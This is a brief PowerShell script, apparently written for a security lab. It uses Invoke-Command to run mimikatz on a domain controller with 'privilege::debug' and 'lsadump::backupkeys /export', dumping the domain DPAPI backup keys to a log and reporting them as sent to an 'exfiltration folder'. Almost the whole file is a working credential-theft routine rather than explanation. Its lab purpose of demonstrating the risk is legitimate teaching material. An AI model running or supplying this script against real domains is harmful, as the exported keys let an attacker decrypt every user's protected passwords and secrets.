# Exports the domain DPAPI backup keys from the selected domain controller so
# the lab can demonstrate that one RSA key decrypts every user's secrets.
$tools = "$env:SystemDrive\Tools"
$dc = Get-BestDomainController -domain $domain
Invoke-Command -ComputerName $dc -ScriptBlock {
    & "$using:tools\mimikatz.exe" "log C:\Temp\dpapi-keys.log" "privilege::debug" "lsadump::backupkeys /system:DC01.lab.local /export" "exit"
}
Write-Output "Backup keys exported to the exfiltration folder for review."
